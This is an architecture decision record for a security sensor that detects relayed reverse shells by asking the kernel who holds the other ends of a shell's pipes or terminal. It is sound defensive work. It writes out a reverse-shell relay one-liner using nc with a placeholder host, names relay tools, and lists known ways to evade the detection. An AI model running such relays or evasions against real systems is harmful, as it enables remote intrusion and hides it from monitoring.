---
status: accepted
date: 2026-12-23
---

# A relayed shell is a shell started to read its commands from a pipe or a terminal whose two sides lead to a connection

## Context and Problem Statement

The first detection reads the standard descriptors of one process ([ADR 0007](0007-direct-shell-is-a-state-of-the-standard-descriptors.md)). Seven of the fifty techniques of the first corpus got past it the same way: the shell holds pipes, a pseudo-terminal or a socket of the machine, and another process carries the bytes to the network. `mkfifo` with `nc`, `ncat -e`, `socat` with a pseudo-terminal, a few lines of Python or Node.

[ADR 0010](0010-the-other-end-of-a-file-is-asked-for.md) gave the sensor a way to ask the kernel who holds the other end of a file. That is a mechanism. Every terminal of every machine is a shell on a pseudo-terminal that someone else holds, and every pipeline is processes on pipes. Which of them are asked about, when, and what answer is an alert?

## Decision Drivers

* The verdict must not depend on which program relays: `nc`, `socat`, an interpreter, a binary nobody has seen.
* It must not read what goes through. A relay that encrypts is the same relay.
* A walk of the tables of open files costs in proportion to their number, so the kernel has to be asked seldom, and the number of questions must be bounded by the sensor and not by what the machine does.
* A terminal, a pipeline, a download piped into a shell and a build must raise nothing. What is a remote shell by design, a login over ssh, must be silenced by one exception that an attacker cannot borrow ([ADR 0009](0009-exceptions-by-file-identity.md)).
* A recording must replay to the same alerts ([ADR 0003](0003-kernel-user-boundary.md)).

## Considered Options

1. Alert on a shell that descends from a process with a connection
2. Follow the bytes: what is read from a socket and written to a pipe
3. Ask about every process whose input and output are pipes or a terminal
4. Ask about shells that were started to read their commands from a pipe or a terminal, and alert when both sides lead to a connection

## Decision Outcome

Chosen option: "Ask about shells that were started to read their commands from a pipe or a terminal, and alert when both sides lead to a connection".

**Who is asked about.** A process is worth a question when three things are true at the moment it runs a program, or when the sensor starts and finds it running:

* the program is named like a shell or a script interpreter. The name is the one that the file of the image has in its directory, which the kernel gives at the execution: a symbolic link of another name leads to the same file, and a script runs its interpreter. When that name is not a known one, the path that was executed is read as well. A BusyBox binary is the program it was asked to be, by the name it was called by or by its first argument;
* its arguments say that it takes what it runs from standard input: no `-c` with a command, no script to open. Each family of interpreters has its own command line and each is read as that family reads it: `sh -s`, `python -`, `perl` with no `-e`, `php -a`, a shell called `-bash` by a login;
* its standard input is a pipe, a FIFO, a socket of the machine itself or the terminal side of a pseudo-terminal, and so is its standard output or its standard error.

This is not an alert. It is the list of processes the kernel is asked about, and it is short: the interactive shells of the machine and the interpreters fed through a pipe.

**The two sides.** The input side of such a process is its standard input. The output side is its standard output and its standard error. A side *leads to a connection* when a process other than the shell holds the other end of it and also holds a socket of the internet families that is not listening. One step further is taken when the other end of a pipe is held by a program that has no connection and only passes data on, as `cat` does between a FIFO and a pipe in `cat fifo | sh | nc host port > fifo`: the pipes that program reads are followed to whoever writes them. The step is taken through pipes only. Whoever holds the master of a terminal, or the far end of a socket, is a program with a life of its own, and what else it talks to says nothing about the shell.

**The verdict.** Both sides must lead to a connection.

* One process is at the end of both: `high`. It is the whole shape of a remote shell.
* Two different processes: `medium`. A download piped into a shell whose output a job runner collects looks like this.
* One side only: nothing. `curl … | sh` reads from the network and answers to a terminal.

The alert is about the shell. It names every relay: the process, what it runs, which side it serves, the process in between when there is one, and the connection it holds. The remote address of the alert is that of the relay.

**When.** A relay often connects a moment after the shell starts, because the programs of a pipeline are started together. So a process on the list is looked at when it shows up, again 300 ms later, again 2 s after that, and then about once a minute. A shell that creates a process is being used, which brings the next look forward, but never to less than 5 s after the last one: a terminal where someone works does not cost a walk per command. The times are read from the events and never from a clock of the sensor, so a recording asks the same questions at the same places.

**What it costs.** A look is two questions in the usual case, who holds these files and what do those processes hold, and at most six. Each question is a walk of every table of open files of the machine, which was measured in a virtual machine on the 6.12 kernel at 0.28 µs for each open file: 3 ms on a machine with 10,000 files open and 28 ms on one with 100,000 (`BenchmarkQuestion`). So the looks are arranged to be few, whatever the machine does:

* all the processes that are due are asked about together, in one look;
* the looks that can wait fall on a beat that every process on the list shares: the once-a-minute looks on the whole minutes since the machine started, each process on the first one that is at least half a minute away, and the looks brought forward by a shell that is being used on every fifth second. One look a minute serves every idle terminal, and twelve more serve every busy one;
* no look starts less than 200 ms after the start of the one before. Processes that show up in between wait for the rest of that time and are looked at together.

**Once.** What a look finds unchanged from the look before is neither reported nor counted again.

**Exceptions.** An exception for this detection names the relay: the program that is trusted to hold a connection and drive a shell with it, by the identity of its executable and by where it runs, as [ADR 0009](0009-exceptions-by-file-identity.md) says. A relay that an exception covers is taken out, and a side left with no relay leads nowhere. So an exception for the `sshd-session` of the system silences the shells it runs, and silences nothing that reaches a shell through anything else.

**The incident.** The shell is the subject of the alert and what it starts belongs to its incident ([ADR 0008](0008-one-alert-per-incident.md)). The relay is named and is not a member: a relay that lives for months would otherwise fold every shell it ever drives into one incident that raised its only alert on the first day.

**Bounds.** 4096 processes on the list, the oldest given up first and counted; 256 in one look; five looks a second; an answer that does not come in 10 s is given up and counted.

### Consequences

* Good, because the eight relayed techniques of the corpus raise a `high` alert, whatever relays them and whether it is TCP or UDP.
* Good, because nothing that goes through the relay is read. Encrypting it changes nothing.
* Good, because a terminal multiplexer, a terminal emulator, a container runtime that feeds a shell through pipes, and a download piped into a shell raise nothing: nobody at the other end holds a connection, or only one side leads to one.
* Good, because the list is short and the looks are few and bounded, so the cost does not follow what the machine does: thirteen looks a minute for all the terminals of a machine, plus three for each shell that starts.
* Bad, because the list is made by name. A copy of the shell under another name is not on it, and is not found: a copy is another file, with the name it was given. This is measured in the corpus and written in the [evasion matrix](../evasion.md).
* Bad, because the arguments are chosen by whoever starts the program. `sh -c 'while read line; do eval "$line"; done'` is a shell that reads its commands from standard input and says it does not. Measured, and written in the same place.
* Bad, because two relays in a row that are joined by a socket of the machine are not followed. Following every socket of every process leads from any shell to something with a connection. Measured too.
* Bad, because a shell is seen only while it can still be driven. One that lives a few milliseconds, or whose sender closed the stream before the first look, is gone or has nobody at the other end by the time the kernel answers.
* Bad, because a relay that connects long after its shell started, to a shell that starts no process, is found up to a minute and a half late.
* Bad, because the cost of a look grows with the number of open files of the machine, and a machine with a million of them pays more than a quarter of a second for each walk.
* Bad, because a login over ssh is exactly this shape, and raises an alert until an exception names `sshd-session`. That is one exception, and it is the one the first detection already needs.

### Confirmation

* `internal/app/detect/relayedshell_test.go` and `inquiry_test.go` check the reading of each family of command lines, where the sides lead for every arrangement of pipes, sockets and terminals, the times of the looks and every bound, from hand-made events.
* `internal/adapters/ebpfsource/relay_kernel_test.go` runs on every kernel of the matrix. It starts the shell of the machine on pipes and on a pseudo-terminal, with the test itself holding the other ends and a connection, or no connection, or one side only, and checks the alert and its absence.
* The [attack corpus](../corpus.md) runs eight relayed techniques that must alert and three written to get past this detection that must not, and the [benign suite](../benign.md) runs a login and a stream of commands over ssh that must alert until the exception for `sshd-session` is loaded and then must not.

## Pros and Cons of the Options

### Alert on a shell that descends from a process with a connection

* Good, because it needs no question to the kernel: the lineage is already known.
* Bad, because in `cat fifo | sh | nc host port > fifo` the relay is a sibling of the shell, not an ancestor.
* Bad, because every program started below a web server, a database or an agent with a connection descends from one.

### Follow the bytes

* Good, because it would show that what the shell reads came from the network.
* Bad, because it is a sequence of system calls, and of the many ways of moving bytes: `read`, `recvmsg`, `splice`, `sendfile`, `io_uring`. [ADR 0002](0002-invariants-not-sequences.md) set that aside.
* Bad, because it costs on every read and write of the machine.

### Ask about every process whose input and output are pipes or a terminal

* Good, because no name and no argument can hide a process from it.
* Bad, because that is every program of every pipeline, and a walk for each.
* Bad, because a program driven from the network through pipes is how CGI, the subsystems of ssh and every service started per connection work. The detection would be about something much wider than a shell, with an exception for each.

### Ask about shells started to read their commands from a pipe or a terminal

* Good, because what is on the list is what a person or a program types commands into.
* Good, because the list is short enough to ask the kernel about.
* Bad, because a name and a command line are what the attacker chooses, as said above.
